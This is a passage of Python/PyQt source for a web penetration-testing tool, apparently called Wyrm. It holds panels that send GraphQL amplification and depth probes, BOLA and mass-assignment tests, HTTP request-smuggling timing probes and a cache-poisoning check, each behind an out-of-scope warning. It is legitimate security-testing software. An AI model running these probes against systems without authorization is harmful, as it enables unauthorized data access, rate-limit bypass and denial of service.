                "Only test systems you are authorized to test. Send anyway?",
                QMessageBox.StandardButton.Yes | QMessageBox.StandardButton.No, QMessageBox.StandardButton.No)
            if ok != QMessageBox.StandardButton.Yes:
                return False
            self._confirmed_hosts.add(host)
        return True

    def _gql_run(self, method, url, headers, body, done):
        self.gql_out.setHtml("<p style='color:#8d8d8d'>Sending…</p>")
        px, verify = self.win.proxies(), self.win.verify_tls()
        self.win.runner.run(lambda: tools.timed_request(method, url, headers, body, px, verify), done)

    @staticmethod
    def _gql_err(r):
        return f"<pre style='color:#da1e28;white-space:pre-wrap'>Request failed: {escape(str(r))}</pre>"

    def _gql_introspect(self):
        url = self.gql_url.text().strip()
        if not self._gql_guard(url):
            return
        body = json.dumps({"query": gql.INTROSPECTION_QUERY})
        self._gql_run("POST", url, {"Content-Type": "application/json"}, body, self._gql_show_introspection)

    def _gql_show_introspection(self, ok, r):
        if not ok:
            self.gql_out.setHtml(self._gql_err(r))
            return
        self._gql_last_schema = r.get("body", "")   # cached for the depth probe's cycle detection
        s = gql.summarize_schema(r.get("body", ""))
        if not s["enabled"]:
            self.gql_out.setHtml(
                f"<p style='color:#24a148'><b>Introspection appears disabled</b> (HTTP {r.get('status')}) — good.</p>"
                "<p style='color:#8d8d8d'>No <code>__schema</code> was returned. Try <b>Suggest fields</b> to "
                "recover names from error messages instead.</p>")
            return
        chips = lambda items: ", ".join(escape(x) for x in items) if items else "<i>none</i>"
        self.gql_out.setHtml(
            "<p style='color:#da1e28'><b>⚠ Introspection is ENABLED</b> — the full schema is exposed to anyone.</p>"
            f"<p><b>Queries ({len(s['query_fields'])}):</b> {chips(s['query_fields'])}</p>"
            f"<p><b>Mutations ({len(s['mutation_fields'])}):</b> {chips(s['mutation_fields'])}</p>"
            f"<p><b>Subscriptions ({len(s['subscription_fields'])}):</b> {chips(s['subscription_fields'])}</p>"
            f"<p><b>Types ({s['type_count']}):</b> {chips(s['type_names'][:80])}</p>"
            "<p style='color:#8d8d8d'>Disable introspection in production; it hands an attacker the attack surface.</p>")

    def _gql_suggest(self):
        url = self.gql_url.text().strip()
        if not self._gql_guard(url):
            return
        body = json.dumps({"query": gql.bad_field_probe("query")})
        self._gql_run("POST", url, {"Content-Type": "application/json"}, body, self._gql_show_suggest)

    def _gql_show_suggest(self, ok, r):
        if not ok:
            self.gql_out.setHtml(self._gql_err(r))
            return
        names = gql.parse_suggestions(r.get("body", ""))
        if names:
            self.gql_out.setHtml(
                "<p style='color:#da1e28'><b>Field suggestions leaked</b> — these real names came back from "
                "'Did you mean …' errors (clairvoyance; works with introspection off):</p><ul>"
                + "".join(f"<li><code>{escape(n)}</code></li>" for n in names) + "</ul>"
                "<p style='color:#8d8d8d'>Disable field suggestions in production to blunt schema recovery.</p>")
        else:
            self.gql_out.setHtml(
                f"<p style='color:#24a148'>No 'Did you mean' suggestions returned (HTTP {r.get('status')}) — "
                "field suggestions look disabled.</p>")

    def _gql_amplify(self):
        url = self.gql_url.text().strip()
        if not self._gql_guard(url):
            return
        q = self.gql_op.toPlainText().strip()
        if not q:
            self.win.toast("Enter an operation first — e.g. { __typename } or login(code:\"0000\").", 3000)
            return
        n = self.gql_count.value()
        if q.startswith(("{", "query", "mutation", "subscription")):
            body = gql.build_json_batch(q, n)          # a full op → JSON-array batch
            mode = f"JSON-array batch ×{n}"
        else:                                           # a bare field → alias amplification
            field, args = q, ""
            if q.endswith(")") and "(" in q:
                field, args = q[:q.index("(")], q[q.index("(") + 1:-1]
            body = json.dumps({"query": gql.build_alias_amplification(field, n, args)})
            mode = f"{n} aliases"
        self._gql_run("POST", url, {"Content-Type": "application/json"}, body,
                      lambda ok, r: self._gql_show_amplify(ok, r, mode))

    def _gql_show_amplify(self, ok, r, mode):
        if not ok:
            self.gql_out.setHtml(self._gql_err(r))
            return
        body = r.get("body", "")
        executed = None
        try:
            data = json.loads(body)
            if isinstance(data, list):
                executed = len(data)                                   # array batch: one result per op
            elif isinstance(data, dict) and isinstance(data.get("data"), dict):
                executed = sum(1 for k in data["data"] if k.startswith("a"))  # aliases a0…aN
        except (ValueError, TypeError):
            pass
        note = (f"the server executed <b>{executed}</b> operations in a single request"
                if executed else "check the raw response below for how many ran")
        colour = "#da1e28" if (executed and executed > 1) else "#8d8d8d"
        self.gql_out.setHtml(
            f"<p style='color:{colour}'><b>Amplification — {escape(mode)}</b> · HTTP {r.get('status')} — {note}.</p>"
            "<p style='color:#8d8d8d'>If many operations run in one request, per-request rate limits and "
            "anti-automation (e.g. OTP/login brute-force protection) can be bypassed.</p>"
            f"<pre style='white-space:pre-wrap;max-height:320px;overflow:auto'>{escape(body[:4000])}</pre>")

    def _gql_csrf(self):
        url = self.gql_url.text().strip()
        if not self._gql_guard(url):
            return
        q = self.gql_op.toPlainText().strip() or "{ __typename }"
        self._gql_run("GET", gql.csrf_get_url(url, q), {}, None, self._gql_show_csrf)

    def _gql_show_csrf(self, ok, r):
        if not ok:
            self.gql_out.setHtml(self._gql_err(r))
            return
        body = r.get("body", "")
        executed = False
        try:
            data = json.loads(body)
            executed = isinstance(data, dict) and data.get("data") not in (None, {}) and not data.get("errors")
        except (ValueError, TypeError):
            pass
        if executed:
            head = ("<p style='color:#da1e28'><b>⚠ The operation executed over GET</b> — the endpoint runs GraphQL "
                    "straight from the query string. A cross-site GET (an <code>&lt;img&gt;</code> or link) triggers "
                    "it with no CSRF token, so any state-changing <b>mutation</b> over GET is CSRF-exploitable.</p>")
        else:
            head = (f"<p style='color:#24a148'><b>GET did not execute the operation</b> (HTTP {r.get('status')}) — "
                    "good; the endpoint likely requires POST with a JSON content-type.</p>")
        self.gql_out.setHtml(head + f"<pre style='white-space:pre-wrap;max-height:280px;overflow:auto'>"
                             f"{escape(body[:3000])}</pre>")

    def _gql_cost(self):
        """Static (no-request) depth/cost analysis of the operation in the editor."""
        q = self.gql_op.toPlainText().strip()
        if not q:
            self.win.toast("Enter an operation above to analyze.", 3000)
            return
        a = gql.assess_cost(q)
        colour = {"high": "#da1e28", "elevated": "#ff832b", "low": "#24a148"}[a["risk"]]
        verdict = {"high": "⚠ High cost", "elevated": "Elevated cost",
                   "low": "Low cost"}[a["risk"]]
        flags = ("".join(f"<li>{escape(f)}</li>" for f in a["flags"])
                 if a["flags"] else "<li>no cost thresholds crossed</li>")
        self.gql_out.setHtml(
            f"<p style='color:{colour}'><b>{verdict}</b> — static analysis (no request sent).</p>"
            f"<p><b>Depth:</b> {a['depth']} &nbsp; <b>Selections:</b> {a['selections']} &nbsp; "
            f"<b>Max breadth:</b> {a['max_breadth']} &nbsp; <b>Aliases:</b> {a['aliases']}</p>"
            f"<ul>{flags}</ul>"
            "<p style='color:#8d8d8d'>Deep nesting or wide fan-out is only exploitable if the server sets no "
            "depth/complexity limit — use <b>Depth probe</b> to confirm against the live endpoint.</p>")

    def _gql_depth_probe(self):
        """Build a deeply-nested query on a self-referential field (from the cached schema) and send
        it once to check whether the server enforces a depth / complexity limit."""
        url = self.gql_url.text().strip()
        if not self._gql_guard(url):
            return
        schema = getattr(self, "_gql_last_schema", None)
        if not schema:
            self.gql_out.setHtml(
                "<p style='color:#ff832b'><b>Run <u>Introspect schema</u> first.</b></p>"
                "<p style='color:#8d8d8d'>The depth probe needs the schema to find a self-referential "
                "field (a cycle like <code>user → friends → user</code>) to nest. If introspection is "
                "disabled, recover a cyclic field with <b>Suggest fields</b> and nest it by hand in the "
                "operation box, then use <b>Analyze cost</b>.</p>")
            return
        cyc = gql.find_cyclic_field(schema)
        if not cyc:
            self.gql_out.setHtml(
                "<p style='color:#24a148'><b>No self-referential cycle found in the schema.</b></p>"
                "<p style='color:#8d8d8d'>Without a type that refers back to itself there is no obvious "
                "unbounded-depth vector from the Query root. Deep DoS is less likely here.</p>")
            return
        depth = self.gql_depth.value()
        probe = gql.build_nested_probe(cyc["root_field"], cyc["cyclic_field"], depth)
        body = json.dumps({"query": probe})
        self._gql_run("POST", url, {"Content-Type": "application/json"}, body,
                      lambda ok, r: self._gql_show_depth(ok, r, cyc, depth))

    def _gql_show_depth(self, ok, r, cyc, depth):
        if not ok:
            self.gql_out.setHtml(self._gql_err(r))
            return
        body = r.get("body", "")
        verdict = gql.analyze_depth_response(body)
        if verdict["protected"]:
            colour, head = "#24a148", "✓ Depth / complexity limit enforced"
        else:
            colour, head = "#da1e28", "⚠ No depth / complexity limit"
        path = escape(f"{cyc['root_field']} → {cyc['cyclic_field']} (×{depth})")
        self.gql_out.setHtml(
            f"<p style='color:{colour}'><b>{head}</b> · HTTP {r.get('status')}</p>"
            f"<p>Probed cycle: <code>{path}</code> on type <code>{escape(cyc['type'])}</code>.</p>"
            f"<p style='color:#8d8d8d'>{escape(verdict['detail'])}. If no limit is enforced, an attacker can "
            "nest far deeper to force unbounded resolver work — a denial-of-service vector. Add a query "
            "depth/complexity limit server-side.</p>"
            f"<pre style='white-space:pre-wrap;max-height:300px;overflow:auto'>{escape(body[:4000])}</pre>")

    # ----------------------------------------------------------------- API Authz (BOLA / mass-assign)
    def _apiauthz(self):
        w = QWidget()
        v = QVBoxLayout(w)
        info = QLabel("Test <b>API authorization</b> from an imported spec: paste or load an "
                      "<b>OpenAPI/Swagger</b>, <b>Postman</b> collection or <b>GraphQL</b> schema, pick a request, "
                      "then check for <b>BOLA/IDOR</b> (swap object IDs) and <b>mass assignment</b> (inject "
                      "privileged fields). In-scope targets only — sends real requests.")
        info.setWordWrap(True)
        info.setObjectName("Muted")
        v.addWidget(info)

        self.az_spec = mono(QPlainTextEdit())
        self.az_spec.setPlaceholderText("Paste an OpenAPI/Swagger JSON, a Postman collection, or a GraphQL "
                                        "introspection result here — or click Load file…")
        self.az_spec.setMaximumHeight(90)
        v.addWidget(self.az_spec)

        irow = QHBoxLayout()
        b_load = QPushButton("Load file…")
        b_load.setToolTip("Load an API description from a .json / .yaml / .yml file")
        b_load.clicked.connect(self._authz_load_file)
        irow.addWidget(b_load)
        irow.addWidget(QLabel("Base URL"))
        self.az_base = mono(QLineEdit())
        self.az_base.setPlaceholderText("https://api.target (used when the spec has no server URL)")
        irow.addWidget(self.az_base, 1)
        b_parse = QPushButton("Parse")
        b_parse.setToolTip("Parse the spec into request templates")
        b_parse.clicked.connect(self._authz_parse)
        irow.addWidget(b_parse)
        v.addLayout(irow)

        prow = QHBoxLayout()
        prow.addWidget(QLabel("Request"))
        self.az_pick = QComboBox()
        self.az_pick.setToolTip("Pick a request template from the parsed spec")
        self.az_pick.currentIndexChanged.connect(self._authz_show_selected)
        prow.addWidget(self.az_pick, 1)
        v.addLayout(prow)

        arow = QHBoxLayout()
        b_bola = QPushButton("Scan BOLA")
        b_bola.setToolTip("Detect object IDs in the selected request and send neighbour-swapped variants — "
                          "a swapped ID that still returns an object is Broken Object Level Authorization")
        b_bola.clicked.connect(self._authz_scan_bola)
        arow.addWidget(b_bola)
        b_mass = QPushButton("Mass-assign")
        b_mass.setToolTip("Add privileged fields (role, is_admin, verified, balance…) to the JSON body and send — "
                          "if the server binds or echoes them, it is vulnerable to mass assignment")
        b_mass.clicked.connect(self._authz_mass)
        arow.addWidget(b_mass)
        arow.addStretch(1)
        v.addLayout(arow)

        # Multi-session replay — the strongest BOLA test: replay the SAME object request as another user.
        v.addWidget(QLabel("Session B headers (another user's <code>Authorization</code> / <code>Cookie</code>) — "
                           "for the replay test"))
        self.az_sessionb = mono(QPlainTextEdit())
        self.az_sessionb.setPlaceholderText("Authorization: Bearer <other-user-token>\nCookie: session=<other-user>")
        self.az_sessionb.setMaximumHeight(56)
        v.addWidget(self.az_sessionb)
        rrow = QHBoxLayout()
        b_replay = QPushButton("Replay as B")
        b_replay.setToolTip("Send the selected request once as its owner (the spec's headers) and once with "
                            "Session B's headers — if B receives the same object, object-level access control is "
                            "broken (BOLA, confirmed by replay, not just response size)")
        b_replay.clicked.connect(self._authz_replay)
        rrow.addWidget(b_replay)
        rrow.addStretch(1)
        v.addLayout(rrow)

        self.az_out = QTextBrowser()
        self.az_out.setOpenLinks(False)
        v.addWidget(self.az_out, 1)
        self._authz_reqs = []
        return w

    def _authz_load_file(self):
        path, _ = QFileDialog.getOpenFileName(self, "Load API description", "",
                                              "API specs (*.json *.yaml *.yml);;All files (*)")
        if not path:
            return
        try:
            with open(path, "r", encoding="utf-8", errors="replace") as fh:
                self.az_spec.setPlainText(fh.read())
        except OSError as e:
            self.win.toast(f"Couldn't read file: {e}", 4000)
            return
        self._authz_parse()

    def _authz_parse(self):
        text = self.az_spec.toPlainText().strip()
        if not text:
            self.win.toast("Paste or load an API spec first.", 3000)
            return
        base = self.az_base.text().strip() or None
        try:
            reqs = apispec.parse(text, base_url=base)
        except Exception as e:  # noqa: BLE001 — a malformed spec must never crash the tool
            self.az_out.setHtml(f"<p style='color:#da1e28'>Couldn't parse the spec: {escape(str(e))}</p>")
            return
        self._authz_reqs = reqs
        self.az_pick.blockSignals(True)
        self.az_pick.clear()
        for r in reqs:
            label = f"{(r.method or 'GET').upper():6} {r.name or r.url}"
            self.az_pick.addItem(label)
        self.az_pick.blockSignals(False)
        if not reqs:
            self.az_out.setHtml("<p style='color:#ff832b'>No requests found in that spec. "
                                "Check it's a valid OpenAPI / Postman / GraphQL document.</p>")
            return
        kind = reqs[0].source or "spec"
        self.az_out.setHtml(f"<p style='color:#24a148'>Parsed <b>{len(reqs)}</b> request(s) from the "
                            f"{escape(kind)} spec. Pick one above, then <b>Scan BOLA</b> or <b>Mass-assign</b>.</p>")
        self.az_pick.setCurrentIndex(0)
        self._authz_show_selected()

    def _authz_current(self):
        i = self.az_pick.currentIndex()
        if 0 <= i < len(self._authz_reqs):
            return self._authz_reqs[i]
        return None

    def _authz_show_selected(self, *_):
        req = self._authz_current()
        if not req:
            return
        ids = apiauthz.find_id_params(req)
        id_html = (", ".join(f"<code>{escape(str(p['where']))}</code>={escape(str(p['value']))} "
                             f"({p['kind']})" for p in ids) if ids else "<i>none detected</i>")
        body = req.body or ""
        mass = "yes" if apiauthz.build_mass_assignment(req) else "no (needs a JSON object body)"
        self.az_out.setHtml(
            f"<p><b>{escape((req.method or 'GET').upper())}</b> <code>{escape(req.full_url())}</code></p>"
            f"<p><b>Object IDs (BOLA targets):</b> {id_html}</p>"
            f"<p><b>Mass-assign candidate:</b> {mass}</p>"
            + (f"<pre style='white-space:pre-wrap;max-height:160px;overflow:auto'>{escape(body[:2000])}</pre>"
               if body else ""))

    def _authz_guard(self, url: str) -> bool:
        host = urlparse(url).hostname or ""
        if not host:
            self.win.toast("The selected request has no valid host.", 3000)
            return False
        eng = self.win.engagement
        if eng and eng.scope and not eng.in_scope(host) and host not in self._confirmed_hosts:
            ok = QMessageBox.question(
                self, "Send to out-of-scope host?",
                f"<b>{host}</b> is not in the scope of engagement '{eng.name}'.\n\n"
                "Only test systems you are authorized to test. Send anyway?",
                QMessageBox.StandardButton.Yes | QMessageBox.StandardButton.No, QMessageBox.StandardButton.No)
            if ok != QMessageBox.StandardButton.Yes:
                return False
            self._confirmed_hosts.add(host)
        return True

    def _authz_scan_bola(self):
        req = self._authz_current()
        if not req:
            self.win.toast("Parse a spec and pick a request first.", 3000)
            return
        if not self._authz_guard(req.full_url()):
            return
        variants = apiauthz.build_bola_variants(req)
        if not variants:
            self.az_out.setHtml("<p style='color:#ff832b'>No object identifiers found in this request — "
                                "nothing to swap. Pick a request with an ID in its path, query or body.</p>")
            return
        method = (req.method or "GET").upper()
        headers = dict(req.headers or {})
        orig_url, orig_body = req.full_url(), req.body
        px, verify = self.win.proxies(), self.win.verify_tls()
        self.az_out.setHtml(f"<p style='color:#8d8d8d'>Sending the original + {len(variants)} variant(s)…</p>")

        def work():
            base = tools.timed_request(method, orig_url, headers, orig_body, px, verify)
            rows = [(v, tools.timed_request(v["method"], v["url"], headers, v["body"], px, verify))
                    for v in variants]
            return base, rows

        self.win.runner.run(work, self._authz_show_bola)

    def _authz_show_bola(self, ok, result):
        if not ok:
            self.az_out.setHtml(f"<pre style='color:#da1e28;white-space:pre-wrap'>Request failed: "
                                f"{escape(str(result))}</pre>")
            return
        base, rows = result
        b_status, b_len = base.get("status"), base.get("len", 0)
        # Use the shared, tested IDOR classifier: a swapped id is a hit only if it returned a 2xx object that is
        # DISTINCT from our own (filters a backend that serves the same page for every id).
        baseline = {"status": base.get("status"), "text": base.get("body", "")}
        probe_resps = {v["note"]: {"status": r.get("status"), "text": r.get("body", "")} for v, r in rows}
        hits = set(bola.idor_hits(baseline, probe_resps))   # 2xx AND a distinct object (strong signal)
        returned_2xx = 0
        out = [f"<p><b>Baseline (authorized):</b> HTTP {b_status}, {b_len} bytes.</p>",
               "<table cellspacing='0' cellpadding='4' style='border-collapse:collapse'>",
               "<tr style='color:#8d8d8d'><th align='left'>Swap</th><th>Status</th><th>Bytes</th>"
               "<th align='left'>Assessment</th></tr>"]
        for v, r in rows:
            st, ln = r.get("status"), r.get("len", 0)
            if v["note"] in hits:
                flag, colour = "⚠ distinct object returned — likely BOLA/IDOR", "#da1e28"
            elif isinstance(st, int) and st in (401, 403, 404):
                flag, colour = "denied / not found (good)", "#24a148"
            elif isinstance(st, int) and 200 <= st < 300:
                # a 2xx for another user's id is suspicious even at the same size — size can't prove it's ours
                returned_2xx += 1
                flag, colour = "200 — object returned (same size); inspect", "#ff832b"
            else:
                flag, colour = "inspect", "#8d8d8d"
            out.append(f"<tr><td><code>{escape(v['note'])}</code></td><td align='center'>{st}</td>"
                       f"<td align='center'>{ln}</td><td style='color:{colour}'>{flag}</td></tr>")
        out.append("</table>")
        if hits:
            head = (f"<p style='color:#da1e28'><b>⚠ {len(hits)} variant(s) returned a distinct object</b> — likely "
                    "BOLA/IDOR. Confirm the data belongs to another user, or use <b>Replay as B</b> for a session "
                    "proof.</p>")
        elif returned_2xx:
            head = (f"<p style='color:#ff832b'><b>{returned_2xx} swapped id(s) returned <code>200</code></b> at the "
                    "same size as your object — can't tell from size alone whether it's someone else's. Inspect the "
                    "bodies, or use <b>Replay as B</b> to prove it.</p>")
        else:
            head = ("<p style='color:#24a148'><b>No cross-object leak</b> — swapped identifiers were denied. "
                    "Still worth a manual look.</p>")
        self.az_out.setHtml(head + "".join(out))

    def _authz_replay(self):
        req = self._authz_current()
        if not req:
            self.win.toast("Parse a spec and pick a request first.", 3000)
            return
        btext = self.az_sessionb.toPlainText().strip()
        if not btext:
            self.win.toast("Enter Session B's headers (another user's Authorization or Cookie) first.", 4000)
            return
        if not self._authz_guard(req.full_url()):
            return
        method = (req.method or "GET").upper()
        url, body = req.full_url(), req.body
        headers_a = dict(req.headers or {})
        b_over = tools.parse_headers(btext)
        lower_b = {k.lower() for k in b_over}            # B's headers replace A's of the same name (auth/cookie)
        headers_b = {k: v for k, v in headers_a.items() if k.lower() not in lower_b}
        headers_b.update(b_over)
        px, verify = self.win.proxies(), self.win.verify_tls()
        self.az_out.setHtml("<p style='color:#8d8d8d'>Replaying as the owner and as Session B…</p>")

        def work():
            ra = tools.timed_request(method, url, headers_a, body, px, verify)
            rb = tools.timed_request(method, url, headers_b, body, px, verify)
            return ra, rb

        self.win.runner.run(work, self._authz_show_replay)

    def _authz_show_replay(self, ok, result):
        if not ok:
            self.az_out.setHtml(f"<pre style='color:#da1e28;white-space:pre-wrap'>Request failed: "
                                f"{escape(str(result))}</pre>")
            return
        ra, rb = result
        owner = {"status": ra.get("status"), "text": ra.get("body", "")}
        other = {"status": rb.get("status"), "text": rb.get("body", "")}
        broken = bola.broken_access(owner, {"Session B": other})
        stb = rb.get("status")
        if broken:
            head = ("<p style='color:#da1e28'><b>⚠ BOLA confirmed</b> — Session B received the same object as its "
                    "owner. A user who should not see this object can read it.</p>")
        elif isinstance(stb, int) and stb in (401, 403, 404):
            head = (f"<p style='color:#24a148'><b>Session B was denied</b> (HTTP {stb}) — object-level access "
                    "control looks correct for this object.</p>")
        else:
            head = (f"<p style='color:#8d8d8d'><b>Inconclusive</b> — Session B's response (HTTP {stb}) differs from "
                    "the owner's. Inspect below; B may have received its own object or an unrelated error.</p>")
        info = (f"Owner (A): HTTP {ra.get('status')}, {ra.get('len', 0)} bytes &nbsp;·&nbsp; "
                f"Session B: HTTP {stb}, {rb.get('len', 0)} bytes")
        self.az_out.setHtml(
            head + f"<p style='color:#8d8d8d'>{escape(info)}</p>"
            f"<pre style='white-space:pre-wrap;max-height:300px;overflow:auto'>{escape((rb.get('body') or '')[:4000])}</pre>")

    def _authz_mass(self):
        req = self._authz_current()
        if not req:
            self.win.toast("Parse a spec and pick a request first.", 3000)
            return
        payload = apiauthz.build_mass_assignment(req)
        if not payload:
            self.win.toast("This request has no JSON object body to mass-assign into (try a POST/PUT/PATCH).", 4000)
            return
        if not self._authz_guard(req.full_url()):
            return
        method = (req.method or "POST").upper()
        headers = dict(req.headers or {})
        headers.setdefault("Content-Type", "application/json")
        url = req.full_url()
        px, verify = self.win.proxies(), self.win.verify_tls()
        self.az_out.setHtml("<p style='color:#8d8d8d'>Sending the mass-assignment body…</p>")

        def work():
            return payload, tools.timed_request(method, url, headers, payload["body"], px, verify)

        self.win.runner.run(work, self._authz_show_mass)

    def _authz_show_mass(self, ok, result):
        if not ok:
            self.az_out.setHtml(f"<pre style='color:#da1e28;white-space:pre-wrap'>Request failed: "
                                f"{escape(str(result))}</pre>")
            return
        payload, r = result
        reflected = apiauthz.reflected_fields(r.get("body", ""), payload["injected"])
        inj = ", ".join(f"<code>{escape(f)}</code>" for f in payload["injected"])
        if reflected:
            head = ("<p style='color:#da1e28'><b>⚠ Possible mass assignment</b> — the server echoed back the "
                    "injected field(s): " + ", ".join(f"<code>{escape(f)}</code>" for f in reflected) +
                    ". Confirm the privilege actually changed.</p>")
        else:
            head = (f"<p style='color:#24a148'><b>No injected field reflected</b> (HTTP {r.get('status')}) — "
                    "the server didn't echo them. Still verify the object state didn't change.</p>")
        self.az_out.setHtml(
            head + f"<p style='color:#8d8d8d'><b>Injected:</b> {inj}</p>"
            f"<pre style='white-space:pre-wrap;max-height:300px;overflow:auto'>{escape(r.get('body', '')[:4000])}</pre>")

    # ----------------------------------------------------------------- Smuggle (desync confirmation)
    def _smuggle(self):
        w = QWidget()
        v = QVBoxLayout(w)
        info = QLabel("<b>Confirm an HTTP request-smuggling (desync)</b> a scan flagged as <i>suspected</i>. "
                      "Wyrm sends a well-formed control request and a timeout probe whose framing makes the "
                      "front-end and back-end disagree on where the body ends; a large delay on the probe but "
                      "not the control is the desync timing signal. <b>Non-destructive</b> — it never smuggles a "
                      "request into another user's connection. In-scope targets only.")
        info.setWordWrap(True)
        info.setObjectName("Muted")
        v.addWidget(info)

        urow = QHBoxLayout()
        urow.addWidget(QLabel("Target"))
        self.sm_url = mono(QLineEdit())
        self.sm_url.setPlaceholderText("https://app.target/login")
        urow.addWidget(self.sm_url, 1)
        v.addLayout(urow)

        orow = QHBoxLayout()
        orow.addWidget(QLabel("Technique"))
        self.sm_tech = QComboBox()
        self.sm_tech.addItems(["CL.TE", "TE.CL"])
        self.sm_tech.setToolTip("CL.TE — front-end uses Content-Length, back-end uses Transfer-Encoding.\n"
                                "TE.CL — the reverse. Try both; a target desyncs on one or the other.")
        orow.addWidget(self.sm_tech)
        orow.addWidget(QLabel("TE header"))
        self.sm_te = QComboBox()
        for te in smuggle.te_obfuscations():
            self.sm_te.addItem(te.replace("\r\n", " ⏎ ").replace("\t", "\\t"), te)
        self.sm_te.setToolTip("Transfer-Encoding obfuscation to try — proxies parse these inconsistently, which "
                              "is what causes the desync")
        orow.addWidget(self.sm_te, 1)
        orow.addWidget(QLabel("Timeout"))
        self.sm_timeout = QSpinBox()
        self.sm_timeout.setRange(5, 20)
        self.sm_timeout.setValue(8)
        self.sm_timeout.setSuffix(" s")
        self.sm_timeout.setToolTip("How long to wait for the hang — the probe is 'slow' if it passes this")
        orow.addWidget(self.sm_timeout)
        v.addLayout(orow)

        brow = QHBoxLayout()
        b = QPushButton("Confirm desync")
        b.setToolTip("Send the control + timeout probe over a raw socket and classify the timing")
        b.clicked.connect(self._smuggle_run)
        brow.addWidget(b)
        brow.addStretch(1)
        v.addLayout(brow)

        self.sm_out = QTextBrowser()
        self.sm_out.setOpenLinks(False)
        v.addWidget(self.sm_out, 1)
        return w

    def _smuggle_guard(self, host: str) -> bool:
        eng = self.win.engagement
        if eng and eng.scope and not eng.in_scope(host) and host not in self._confirmed_hosts:
            ok = QMessageBox.question(
                self, "Run a desync probe on an out-of-scope host?",
                f"<b>{host}</b> is not in the scope of engagement '{eng.name}'.\n\n"
                "Request-smuggling probes send deliberately malformed framing over a raw socket. Only test "
                "systems you are authorized to test. Proceed?",
                QMessageBox.StandardButton.Yes | QMessageBox.StandardButton.No, QMessageBox.StandardButton.No)
            if ok != QMessageBox.StandardButton.Yes:
                return False
            self._confirmed_hosts.add(host)
        return True

    def _smuggle_run(self):
        raw = self.sm_url.text().strip()
        if not raw:
            self.win.toast("Enter the target URL first.", 3000)
            return
        u = urlparse(raw if "://" in raw else "https://" + raw)
        host = u.hostname
        if not host:
            self.win.toast("Enter a valid URL.", 3000)
            return
        if not self._smuggle_guard(host):
            return
        tls = (u.scheme != "http")
        port = u.port or (443 if tls else 80)
        path = u.path or "/"
        te = self.sm_te.currentData() or "Transfer-Encoding: chunked"
        tech = self.sm_tech.currentText()
        probe_fn = smuggle.clte_timeout_probe if tech == "CL.TE" else smuggle.tecl_timeout_probe
        control = smuggle.control_request(host, path).encode("latin-1")
        test = probe_fn(host, path, te).encode("latin-1")
        timeout = float(self.sm_timeout.value())
        self.sm_out.setHtml("<p style='color:#8d8d8d'>Sending control + probe over a raw socket…</p>")

        def work():
            base = desync.probe(host, port, tls, control, timeout)
            tst = desync.probe(host, port, tls, test, timeout)
            return base, tst

        self.win.runner.run(work, lambda ok, r: self._smuggle_show(ok, r, tech))

    @staticmethod
    def _smuggle_timing(p):
        when = "timed out" if p.timed_out else f"{p.elapsed:.2f}s"
        return f"{when}" + (f", HTTP {p.status}" if p.status else "")

    def _smuggle_show(self, ok, result, tech):
        if not ok:
            self.sm_out.setHtml(f"<pre style='color:#da1e28;white-space:pre-wrap'>Probe failed: "
                                f"{escape(str(result))}</pre>")
            return
        base, tst = result
        vd = desync.verdict(base, tst, threshold=5.0)
        if vd["vulnerable"]:
            colour, head = "#da1e28", f"⚠ Desync timing signal ({tech}) — likely request smuggling"
        elif "unreliable" in vd["reason"]:
            colour, head = "#ff832b", f"Inconclusive ({tech})"
        else:
            colour, head = "#24a148", f"No desync signal ({tech})"
        self.sm_out.setHtml(
            f"<p style='color:{colour}'><b>{head}</b></p>"
            f"<p>{escape(vd['reason'])}</p>"
            f"<p style='color:#8d8d8d'><b>Control:</b> {escape(self._smuggle_timing(base))} &nbsp;·&nbsp; "
            f"<b>Probe:</b> {escape(self._smuggle_timing(tst))}</p>"
            "<p style='color:#8d8d8d'>Timing is noisy — re-run when the network is quiet to be sure. This probe "
            "only delays its own connection; do not escalate to a victim-poisoning payload without explicit "
            "authorization.</p>")

    # ----------------------------------------------------------------- Cache Poison (unkeyed-header proof)
    def _cachepoison(self):
        w = QWidget()
        v = QVBoxLayout(w)
        info = QLabel("<b>Prove a web cache poisoning</b> a scan flagged as <i>suspected</i>. Wyrm adds a unique "
                      "cache-buster to the URL so it only ever poisons <i>its own</i> cache key — never the live "
                      "page real users share — then sends an unkeyed header carrying a canary and re-fetches the "
                      "same URL <b>without</b> the header. If the canary comes back, a shared cache stored and "
                      "served the poisoned response: <b>confirmed</b>. In-scope targets only.")
        info.setWordWrap(True)
        info.setObjectName("Muted")
        v.addWidget(info)

        urow = QHBoxLayout()
        urow.addWidget(QLabel("Target"))
        self.cp_url = mono(QLineEdit())
        self.cp_url.setPlaceholderText("https://app.target/")
        urow.addWidget(self.cp_url, 1)
        v.addLayout(urow)

        hrow = QHBoxLayout()
        hrow.addWidget(QLabel("Unkeyed header"))
        self.cp_header = QComboBox()
        self.cp_header.addItems(cachepoison.UNKEYED_HEADERS)
        self.cp_header.setToolTip("The request header a shared cache likely ignores when keying, but the origin "
                                  "may reflect. Try each; a target is usually vulnerable through one specific header.")
        hrow.addWidget(self.cp_header, 1)
        hrow.addWidget(QLabel("Timeout"))
        self.cp_timeout = QSpinBox()
        self.cp_timeout.setRange(5, 30)
        self.cp_timeout.setValue(15)
        self.cp_timeout.setSuffix(" s")
        hrow.addWidget(self.cp_timeout)
        v.addLayout(hrow)

        brow = QHBoxLayout()
        b = QPushButton("Prove poisoning")
        b.setToolTip("Poison a cache-busted key with the header, then re-fetch it without the header")
        b.clicked.connect(self._cachepoison_run)
        brow.addWidget(b)
        brow.addStretch(1)
        v.addLayout(brow)

        self.cp_out = QTextBrowser()
        self.cp_out.setOpenLinks(False)
        v.addWidget(self.cp_out, 1)
        return w

    def _cachepoison_guard(self, host: str) -> bool:
        eng = self.win.engagement
        if eng and eng.scope and not eng.in_scope(host) and host not in self._confirmed_hosts:
            ok = QMessageBox.question(
                self, "Run a cache-poisoning probe on an out-of-scope host?",
                f"<b>{host}</b> is not in the scope of engagement '{eng.name}'.\n\n"
                "Cache-poisoning probes inject unkeyed headers and can leave a marker in a shared cache (only on "
                "a unique cache-busted key). Only test systems you are authorized to test. Proceed?",
                QMessageBox.StandardButton.Yes | QMessageBox.StandardButton.No, QMessageBox.StandardButton.No)
            if ok != QMessageBox.StandardButton.Yes:
                return False
            self._confirmed_hosts.add(host)
        return True

    def _cachepoison_run(self):
        raw = self.cp_url.text().strip()
        if not raw:
            self.win.toast("Enter the target URL first.", 3000)
            return
        u = urlparse(raw if "://" in raw else "https://" + raw)
        host = u.hostname
        if not host:
            self.win.toast("Enter a valid URL.", 3000)
            return
        if not self._cachepoison_guard(host):
            return
        base = raw if "://" in raw else "https://" + raw
